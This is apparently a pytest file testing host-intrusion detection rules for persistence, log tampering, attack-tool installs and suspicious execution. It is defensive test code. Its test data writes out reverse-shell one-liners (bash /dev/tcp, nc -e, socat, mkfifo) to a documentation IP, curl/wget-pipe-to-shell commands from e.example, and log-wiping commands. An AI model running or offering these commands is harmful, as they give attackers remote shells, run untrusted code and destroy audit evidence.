"""WP-12 rules R09-R12: true positives and benign cases per rule."""

# ruff: noqa: S108, E501  (temp paths and attack command lines are test data)
from datetime import timedelta
from typing import Any

from app.detect.base import EventView, Severity
from app.detect.rules.r09_persistence import Persistence
from app.detect.rules.r10_defense_evasion import DefenseEvasion, wipe_reason
from app.detect.rules.r11_packages import Packages
from app.detect.rules.r12_suspicious_exec import SuspiciousExec, classify
from app.detect.testing import OTHER_SERVER, T0, event, run_rule

H = timedelta(hours=1)
D = timedelta(days=1)
NOW = T0 + H


def audit(key: str, path: str, exe: str = "/usr/bin/tee", **kw: Any) -> EventView:
    return event("file_access", outcome="success", target_file=path, actor_user="alice",
                 actor_process=exe, details={"audit_key": key, "syscall": "257"}, **kw)  # fmt: skip


def started(unit: str, at: timedelta = timedelta(0), **kw: Any) -> EventView:
    return event("unit_started", outcome="success", target_unit=unit, at=at, **kw)


def history(days: int = 10) -> list[EventView]:
    """A server with `days` of history: nginx starting every day."""
    return [started("nginx.service", at=-(days - i) * D) for i in range(days)]


# --- R09 -------------------------------------------------------------------------------------
class TestR09:
    rule = Persistence()

    def test_systemd_unit_file_written(self) -> None:
        [a] = run_rule(self.rule, [audit("bastion_persistence", "/etc/systemd/system/x.service")],
                       now=NOW)  # fmt: skip
        assert a.title == "systemd file written: /etc/systemd/system/x.service"
        assert a.severity == Severity.HIGH and a.entities["file"].endswith("x.service")

    def test_cron_file_written(self) -> None:
        [a] = run_rule(self.rule, [audit("bastion_persistence", "/etc/cron.d/backdoor")], now=NOW)
        assert a.entities["kind"] == "cron_file"

    def test_crontab_replaced(self) -> None:
        e = event("crontab_replace", outcome="success", actor_user="www-data",
                  target_user="www-data")  # fmt: skip
        [a] = run_rule(self.rule, [e], now=NOW)
        assert a.title == "crontab of www-data changed" and a.entities["user"] == "www-data"

    def test_new_service_on_established_server(self) -> None:
        [a] = run_rule(self.rule, [*history(), started("evil.service")], now=NOW)
        assert a.title == "New service started: evil.service"
        assert a.dedup_key.endswith(":evil.service")

    def test_benign_package_writes_unit_files(self) -> None:
        e = audit("bastion_persistence", "/etc/systemd/system/nginx.service", exe="/usr/bin/dpkg")
        assert run_rule(self.rule, [e], now=NOW) == []

    def test_benign_new_server_has_no_baseline(self) -> None:
        events = [started("nginx.service", at=-2 * D), started("app.service")]
        assert run_rule(self.rule, events, now=NOW) == []

    def test_benign_known_and_transient_units(self) -> None:
        events = [*history(), started("nginx.service"), started("session-7.scope"),
                  started("apt-daily.service"), started("user@1000.service")]  # fmt: skip
        assert run_rule(self.rule, events, now=NOW) == []

    def test_benign_tenant_tuned_units_and_users(self) -> None:
        cfg = {"extra_ignore_units": ["backup-*.service"], "ignore_users": ["ansible"]}
        events = [
            *history(),
            started("backup-nightly.service"),
            event("crontab_replace", outcome="success", actor_user="ansible", target_user="root"),
        ]
        assert run_rule(self.rule, events, config=cfg, now=NOW) == []

    def test_benign_old_change_and_crontab_list(self) -> None:
        events = [
            audit("bastion_persistence", "/etc/cron.d/old", at=-3 * D),
            event("crontab_list", outcome="success", actor_user="bob"),
        ]
        assert run_rule(self.rule, events, now=NOW) == []


# --- R10 -------------------------------------------------------------------------------------
class TestR10:
    rule = DefenseEvasion()

    def test_rsyslog_stopped(self) -> None:
        [a] = run_rule(self.rule, [event("logging_stopped")])
        assert a.entities["kind"] == "rsyslog_stopped" and a.severity is None

    def test_auditd_unit_stopped(self) -> None:
        e = event("unit_stopped", outcome="success", target_unit="auditd.service")
        [a] = run_rule(self.rule, [e])
        assert a.title == "auditd.service stopped"

    def test_log_file_truncated(self) -> None:
        e = audit("bastion_log_tamper", "/var/log/auth.log", exe="/usr/bin/truncate")
        [a] = run_rule(self.rule, [e])
        assert a.severity == Severity.HIGH and a.entities["file"] == "/var/log/auth.log"

    def test_wipe_commands(self) -> None:
        for cmd in ("auditctl -D", "/sbin/auditctl -e 0", "shred -u /var/log/auth.log",
                    "journalctl --vacuum-time=1s", "rm -f /root/.bash_history",
                    "systemctl stop rsyslog"):  # fmt: skip
            e = event("process_exec", outcome="success", actor_user="mallory", command=cmd)
            [a] = run_rule(self.rule, [e])
            assert a.entities["kind"] == "wipe_command", cmd

    def test_server_silent(self) -> None:
        e = event("server_silent", source="bastion", details={"quiet_s": 1200, "threshold_s": 900})
        [a] = run_rule(self.rule, [e])
        assert a.title == "Server silent for 20 min" and a.entities["quiet_s"] == 1200

    def test_benign_other_units_and_logrotate(self) -> None:
        events = [
            event("unit_stopped", outcome="success", target_unit="nginx.service"),
            audit("bastion_log_tamper", "/var/log/syslog.1", exe="/usr/sbin/logrotate"),
            audit("bastion_identity", "/etc/passwd"),
        ]
        assert run_rule(self.rule, events) == []

    def test_benign_normal_commands(self) -> None:
        events = [event("process_exec", outcome="success", actor_user="bob", command=c)
                  for c in ("tail -f /var/log/syslog", "journalctl -u nginx",
                            "auditctl -l", "systemctl status rsyslog")]  # fmt: skip
        assert run_rule(self.rule, events) == []

    def test_lost_lines_one_alert_per_server_and_hour(self) -> None:
        # Stress test 2026-12-06: a 30k-line burst made journald drop 3318 lines and
        # nothing told Bastion. Overlapping heartbeat windows report the same loss.
        lost = [event("log_lines_lost", source="heartbeat", at=timedelta(minutes=m),
                      details={"missed": n, "window_min": 15})
                for m, n in ((1, 3318), (6, 3318), (11, 3319))]  # fmt: skip
        other = event("log_lines_lost", source="heartbeat", server_id=OTHER_SERVER,
                      details={"missed": 5})  # fmt: skip
        alerts = run_rule(self.rule, [*lost, other])
        assert len(alerts) == 2
        [a] = [x for x in alerts if x.server_id != OTHER_SERVER]
        assert a.entities["missed"] == 3319 and len(a.evidence) == 3
        assert a.title == "Server dropped 3319 log lines before forwarding them"

    def test_benign_lost_lines_tuned_out(self) -> None:
        e = event("log_lines_lost", source="heartbeat", details={"missed": 9})
        assert run_rule(self.rule, [e], config={"report_lost_lines": False}) == []

    def test_benign_silence_tuned_out(self) -> None:
        e = event("server_silent", source="bastion", details={"quiet_s": 1200})
        assert run_rule(self.rule, [e], config={"report_silence": False}) == []


def test_wipe_reason_none() -> None:
    assert wipe_reason(None) is None and wipe_reason("ls /var/log") is None


# --- R11 -------------------------------------------------------------------------------------
def pkg(name: str, op: str = "install", at: timedelta = timedelta(0), **kw: Any) -> EventView:
    return event(f"package_{op}", outcome="success", target_package=name, at=at, **kw)


def maintenance(days: int = 10, hour_offset: timedelta = timedelta(0)) -> list[EventView]:
    """Package installs at the same hour on `days` days before T0."""
    return [pkg(f"lib{i}", at=-(days - i) * D + hour_offset) for i in range(days)]


class TestR11:
    rule = Packages()

    def test_offensive_tool_installed(self) -> None:
        [a] = run_rule(self.rule, [pkg("nmap", actor_user="alice")], now=NOW)
        assert a.title == "Attack tool installed: nmap" and a.severity == Severity.HIGH
        assert a.entities["by_user"] == "alice"

    def test_apt_and_dpkg_lines_are_one_alert(self) -> None:
        events = [pkg("hydra"), pkg("hydra", source="dpkg")]
        [a] = run_rule(self.rule, events, now=NOW)
        assert len(a.evidence) == 2

    def test_security_tool_removed(self) -> None:
        [a] = run_rule(self.rule, [pkg("auditd", op="purge")], now=NOW)
        assert a.entities["kind"] == "security_removed"

    def test_change_at_unusual_hour(self) -> None:
        events = [*maintenance(), pkg("strange-pkg", at=6 * H - 60 * H)]  # 06:00 from T0's hour
        # Make the event recent: run "now" right after it.
        found = run_rule(self.rule, events, now=T0 - 54 * H + timedelta(minutes=5))
        [a] = [d for d in found if d.entities["kind"] == "unusual_time"]
        assert a.entities["packages"] == ["strange-pkg"] and a.severity is None

    def test_benign_usual_hour(self) -> None:
        assert run_rule(self.rule, [*maintenance(), pkg("curl")], now=NOW) == []

    def test_benign_new_server_little_history(self) -> None:
        events = [pkg("a", at=-2 * D), pkg("b", at=-1 * D), pkg("c", at=5 * H)]
        assert run_rule(self.rule, events, now=NOW + 5 * H) == []

    def test_benign_upgrades_and_allowed_tools(self) -> None:
        events = [*maintenance(), pkg("openssl", op="upgrade", at=7 * H),
                  pkg("tcpdump"), pkg("nmap")]  # fmt: skip
        found = run_rule(self.rule, events, config={"allow_packages": ["nmap"]}, now=NOW + 7 * H)
        assert found == []

    def test_benign_other_server_history_does_not_count(self) -> None:
        events = [*maintenance(), pkg("x", at=5 * H, server_id=OTHER_SERVER)]
        assert run_rule(self.rule, events, now=NOW + 5 * H) == []


# --- R12 -------------------------------------------------------------------------------------
def exec_(command: str, exe: str = "/usr/bin/bash", **kw: Any) -> EventView:
    kw.setdefault("actor_user", "www-data")
    return event("process_exec", outcome="success", actor_process=exe,
                 command=command, **kw)  # fmt: skip


class TestR12:
    rule = SuspiciousExec()

    def test_reverse_shells(self) -> None:
        for cmd in ("bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
                    "nc 203.0.113.9 4444 -e /bin/sh",
                    "socat tcp:203.0.113.9:4444 exec:/bin/bash,pty",
                    "python3 -c import socket,subprocess,os;s=socket.socket();os.dup2(s.fileno(),0)",
                    "sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 1 >/tmp/f"):  # fmt: skip
            [a] = run_rule(self.rule, [exec_(cmd)])
            assert (a.entities["kind"], a.severity) == ("reverse_shell", Severity.CRITICAL), cmd

    def test_download_and_execute(self) -> None:
        for cmd in ("sh -c curl -fsSL http://203.0.113.9/x.sh | sh",
                    "bash -c wget -qO- http://e.example/i | sudo bash",
                    "sh -c echo aGk= | base64 -d | bash",
                    "sh -c wget http://e.example/m -O /tmp/m && chmod +x /tmp/m"):  # fmt: skip
            [a] = run_rule(self.rule, [exec_(cmd)])
            assert a.entities["kind"] == "download_execute", cmd

    def test_binary_from_tmp(self) -> None:
        events = [exec_("/dev/shm/.x -o pool", exe="/dev/shm/.x"),
                  exec_("/dev/shm/.x -o pool", exe="/dev/shm/.x")]  # fmt: skip
        [a] = run_rule(self.rule, events)
        assert a.entities["kind"] == "temp_exec" and a.event_count == 2

    def test_cron_and_sudo_commands_are_checked(self) -> None:
        cron = event("cron_job_run", outcome="success", actor_user="www-data",
                     command="curl -s http://e.example/u | sh")  # fmt: skip
        sudo = event("sudo_command", outcome="success", actor_user="bob",
                     command="/bin/bash -c bash -i >& /dev/tcp/203.0.113.9/53 0>&1")  # fmt: skip
        assert {a.entities["source"] for a in run_rule(self.rule, [cron, sudo])} == {
            "cron_job_run", "sudo_command"}  # fmt: skip

    def test_benign_downloads_and_shells(self) -> None:
        events = [exec_(c) for c in ("curl -fsSL -o /usr/share/keyrings/k.gpg https://e.example/k",
                                     "wget https://e.example/file.tar.gz", "bash /opt/app/run.sh",
                                     "python3 -m http.server", "nc -z db 5432")]  # fmt: skip
        assert run_rule(self.rule, events) == []

    def test_benign_build_tools_in_tmp(self) -> None:
        events = [exec_("/tmp/go-build123/b001/exe/app", exe="/tmp/go-build123/b001/exe/app"),
                  exec_("/tmp/.mount_x/AppRun", exe="/tmp/.mount_x/AppRun")]  # fmt: skip
        assert run_rule(self.rule, events) == []

    def test_benign_tenant_exceptions(self) -> None:
        cfg = {"ignore_commands": ["sh -c curl -fsSL https://get.docker.com | sh"],
               "ignore_users": ["deploy"]}  # fmt: skip
        events = [exec_("sh -c curl -fsSL https://get.docker.com | sh"),
                  exec_("/tmp/installer", exe="/tmp/installer", actor_user="deploy")]  # fmt: skip
        assert run_rule(self.rule, events, config=cfg) == []


def test_classify_is_pure_matching() -> None:
    # Hostile content is only matched; odd input never raises.
    assert classify("$(rm -rf /)") is None and classify("") is None and classify(None) is None
    assert classify("x" * 100_000 + " | sh") is None  # capped before matching


def test_r11_matches_arch_qualified_names() -> None:
    # apt and dpkg log "name:arch"; found by the WP-14 dataset replay.
    events = [pkg("nmap:amd64"), pkg("nmap:amd64", source="dpkg"), pkg("auditd:arm64", op="purge")]
    found = sorted(
        (a.entities["kind"], a.entities["package"]) for a in run_rule(Packages(), events, now=NOW)
    )
    assert found == [("offensive", "nmap"), ("security_removed", "auditd")]
